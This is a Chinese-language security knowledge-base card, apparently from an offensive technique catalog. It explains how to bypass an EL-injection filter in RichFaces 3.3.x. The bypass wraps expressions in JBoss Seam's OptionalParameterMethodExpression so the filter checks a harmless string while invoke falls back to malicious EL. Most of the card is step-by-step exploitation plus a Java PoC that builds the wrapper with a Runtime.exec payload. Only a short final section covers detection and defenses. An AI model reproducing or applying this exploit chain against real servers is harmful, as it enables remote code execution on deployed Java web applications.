---
id: web-java-expression-el-filter-expression-mismatch-optionalparam
title: EL 注入过滤绕过：MethodExpression 的 getExpressionString 返回安全表达式，invoke 抛 MethodNotFoundException 后回退执行恶意表达式
type: scenario
domain: web
path: web/java/expression
technique: el-method-expression-check-invoke-mismatch
aliases:
- OptionalParameterMethodExpression
- withParam withNoParam
- LegacyMethodBinding
- getExpressionString 与 invoke 不一致
- 错误处理机制绕过 EL 过滤
- RF-14310 过滤绕过
- not allowd execute 绕过
tags:
- java
- el
- expression-injection
- filter-bypass
- method-expression
- richfaces
- seam
- deserialization
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V852
  verified_at: '2026-11-16T08:21:11+08:00'
  notes: 已对照原文与图21核对：OptionalParameterMethodExpression.getExpressionString返回withParam、invoke先withParam捕获MethodNotFoundException后回退withNoParam(Object[0])，#{request.toString }末尾空格触发异常，与卡片一致；通用技巧无版本，未set-versions
---

## 一句话结论

当 EL 注入点的防护是「先 `paint.getExpressionString()` 取出表达式做正则检查，再 `paint.invoke(...)` 执行同一个对象」时，可以注入一个 `MethodExpression` 包装器，让检查时读到的是无害表达式、执行时却回退到另一条恶意表达式：JBoss Seam 的 `org.jboss.seam.el.OptionalParameterMethodExpression` 的 `getExpressionString()` 返回 `withParam`，`invoke()` 先执行 `withParam`、捕获 `MethodNotFoundException` 后再执行 `withNoParam`——给 `withParam` 一个能过检查但必然抛方法不存在异常的表达式（如末尾加空格），恶意 EL 放在 `withNoParam`，过滤与执行的对象不一致即被绕过。

## 原理

- **过滤模式**：RichFaces `Paint2DResource#send` 一类代码先 `String expr = paint.getExpressionString();`，用 `Pattern.matches("[^\\\\()]*", expr)`（禁反斜杠与括号）与 `.*getClass.*` 检查，通过后再 `paint.invoke(FacesContext, args)`。检查与执行作用在同一个 `MethodBinding`/`MethodExpression` 对象上，但两者读取的**内容**可以不同。
- **LegacyMethodBinding**（`com.sun.facelets.el`）：`javax.faces.el.MethodBinding` 的子类，内部持有一个 `javax.el.MethodExpression`，把 `getExpressionString()` 与 `invoke()` 委托给它，并在调用时统一处理异常——作为「MethodBinding 壳」让 `MethodExpression` 能进入只接受 MethodBinding 的执行点。
- **OptionalParameterMethodExpression**（`org.jboss.seam.el`）：实现 `javax.el.MethodExpression`，内部持有 `withParam` 与 `withNoParam` 两个表达式：
  - `getExpressionString()` 返回 `withParam.getExpressionString()`；
  - `invoke(ctx, args)` 先 `withParam.invoke(ctx, args)`；若抛出 `MethodNotFoundException`，则改为 `withNoParam.invoke(ctx, new Object[0])`；若再抛则重新抛出原异常。
- **绕过构造**：
  - `withParam` 放一个不含括号/反斜杠、也不含 `getClass` 的无害表达式，但让它在求值时找不到方法：`#{request.toString }`（`toString ` 末尾带空格，方法名无效 → `MethodNotFoundException`）。`getExpressionString()` 返回的正是这串，能通过 `[^\\()]*` 检查。
  - `withNoParam` 放真正的恶意 EL（可含括号、`getClass` 等被过滤字符），检查阶段从不读取它。
  - 执行时 `withParam` 如预期抛 `MethodNotFoundException`，回退到 `withNoParam`，恶意表达式执行。
- **为什么成立**：防护基于「用字符串形式检查表达式」，而表达式对象的 `getExpressionString`/`invoke` 语义可由攻击者控制的对象图决定（尤其是 EL 注入点本身由反序列化对象提供时）；只要两个方法的取值来源不同，检查就与执行脱钩。
- **实例化细节**：`OptionalParameterMethodExpression` 在外部包中且非显式 public，需要反射取构造器并 `setAccessible(true)` 后 `newInstance(withParam, withNoParam)`；`MethodExpressionImpl` 等类可能缺 `serialVersionUID`，序列化前需与目标依赖版本匹配（引入相同版本的 `tomcat-el-api` 或本地补同名类）。

## 触发条件

- 应用存在 EL 求值点，且防护实现为「`getExpressionString()` 检查 + `invoke()` 执行」两步，检查与执行不是同一解析结果。
- 攻击者能控制进入求值点的对象/表达式包装（如通过反序列化注入 `MethodBinding`/`MethodExpression` 对象图，RichFaces RF-14310 即是此场景）。
- 类路径中存在可作包装的 `MethodExpression` 实现（Seam 的 `OptionalParameterMethodExpression`、自定义包装类）以及异常回退逻辑；或攻击者可自带等效类。
- 过滤正则只匹配 `getExpressionString()` 返回的字符串，且未对对象类型/类名做限制。

## 利用步骤

1. 找到「检查字符串、执行对象」的 EL 过滤点（如 RichFaces `Paint2DResource#send`：正则禁 `\`、`(`、`getClass` 后 `paint.invoke`）。
2. 准备恶意 EL（可自由使用括号与 `getClass`），准备会抛 `MethodNotFoundException` 的无害表达式（如 `#{request.toString }`，注意末尾空格）。
3. 反射实例化 `org.jboss.seam.el.OptionalParameterMethodExpression(MethodExpression withParam, MethodExpression withNoParam)`；`withParam` = 无害表达式，`withNoParam` = 恶意 EL。
4. 用 `com.sun.facelets.el.LegacyMethodBinding` 包裹该 `MethodExpression`，得到可放进 `MethodBinding` 执行点的对象；按注入点要求放入反序列化对象图（如 RichFaces `ImageData._paint`，经 `StateHolderSaver` 包裹）。
5. 触发求值：过滤读到 `withParam` 的安全表达式通过检查；`invoke` 时 `withParam` 抛异常并回退执行 `withNoParam`，命令执行（原文弹出计算器验证）。
6. 若回退未触发，确认异常类型确实是 `MethodNotFoundException`（方法名带空格/不存在），并检查两次调用的参数个数差异（`withNoParam` 使用空参数数组）。

## PoC

以 JBoss Seam 类为例（Java，构造侧）：

```java
import com.sun.facelets.el.LegacyMethodBinding;
import javax.el.MethodExpression;
import javax.el.MethodExpressionImpl;
import javax.faces.el.MethodBinding;
import java.lang.reflect.Constructor;

String evilEL = "#{request.getClass().getClassLoader().loadClass(\"java.lang.Runtime\")"
              + ".getMethod(\"getRuntime\").invoke(null).exec(\"calc\")}";
// 检查通过的无害表达式：末尾空格 -> invoke 时 MethodNotFoundException
MethodExpression safe = new MethodExpressionImpl("#{request.toString }", null, null, null, null,
        new Class[]{java.io.OutputStream.class, Object.class});
MethodExpression evil = new MethodExpressionImpl(evilEL, null, null, null, null,
        new Class[]{java.io.OutputStream.class, Object.class});

Constructor<?> c = Class.forName("org.jboss.seam.el.OptionalParameterMethodExpression")
        .getDeclaredConstructor(MethodExpression.class, MethodExpression.class);
c.setAccessible(true);
MethodExpression wrapper = (MethodExpression) c.newInstance(safe, evil);

MethodBinding binding = new LegacyMethodBinding(wrapper);   // 交给只认 MethodBinding 的执行点
```

对应的被绕过过滤逻辑（RichFaces 3.3.x `Paint2DResource#send` 形态）：

```java
MethodBinding paint = (MethodBinding) UIComponentBase.restoreAttachedState(context, data._paint);
String expr = paint.getExpressionString();                 // 读到 withParam 的安全串
if (!Pattern.matches("[^\\\\()]*", expr) || Pattern.matches(".*getClass.*", expr))
    throw new IllegalArgumentException("not allowd execute.");
paint.invoke(FacesContext.getCurrentInstance(), new Object[]{graphics, data._data});  // 回退执行 withNoParam
```

## 变体与关联

- [[web-java-framework-richfaces-rf14310-paint2d-data-deser-el-rce]]：本技术落地的完整产品链（`/DATA/` 反序列化 → `ImageData._paint` → EL 注入 → RCE）。
- [[web-java-expression-el-injection-waf-bypass-scanner-echo]]：另一类 EL 过滤绕过（对请求字符串做关键字 WAF 时用方括号/拼接），与本卡「检查对象与执行对象的表达式不同」互补。
- 变体：任何「先序列化字符串检查、再执行对象」的表达式/模板过滤都可能有同类问题；可自写实现 `javax.el.MethodExpression` 的包装类复刻 `withParam`/`withNoParam` 回退；也可寻找其它带错误回退语义的框架类。
- 边界：若过滤直接解析表达式并执行同一 AST（如先 parse 再 eval 同一节点），或对对象类做白名单/拒绝 `MethodBinding` 反序列化，该方法不成立。

## 检测与防御

- 检测：请求/反序列化数据中出现 `OptionalParameterMethodExpression`、`LegacyMethodBinding`、`StateHolderSaver` 等表达式包装类；EL 过滤日志中出现 `MethodNotFoundException` 后仍继续执行；表达式字符串带末尾空格等异常空白。
- 修复：不要用 `getExpressionString()` 的字符串做安全检查后再 `invoke()` 同一对象——应先对表达式做一次解析（parse），检查解析结果，再执行同一个解析结果（AST/节点），或对表达式对象做类型白名单（只允许框架自身的表达式实现）。
- 加固：反序列化白名单排除 `MethodExpression`/`MethodBinding`/`StateHolderSaver` 等可携带任意表达式的类；升级到修复版本（RichFaces 不再支持 3.x，建议迁移）。
